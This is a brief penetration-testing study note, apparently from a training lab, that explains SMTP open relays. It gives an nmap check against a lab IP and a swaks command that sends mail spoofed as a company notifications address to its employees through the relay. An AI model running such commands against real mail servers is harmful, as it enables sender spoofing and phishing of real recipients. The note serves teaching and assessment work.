An open relay is a Simple Mail Transfer Protocol (`SMTP`) server, which is improperly configured and allows an unauthenticated email relay. Messaging servers that are accidentally or intentionally configured as open relays allow mail from any source to be transparently re-routed through the open relay server. This behavior masks the source of the messages and makes it look like the mail originated from the open relay server.

# Permissions & Conditions
Check that the server meets the conditions to be an open relay:
```shell-session
nmap -p25 -Pn --script smtp-open-relay 10.10.11.213
```
# Exploiting Open Relay
Use any email client to use the mail server to send out mail:
```shell-session
swaks --from notifications@inlanefreight.com --to employees@inlanefreight.com --header 'Subject: Hello' --body 'Hi...' --server 10.10.11.213
```
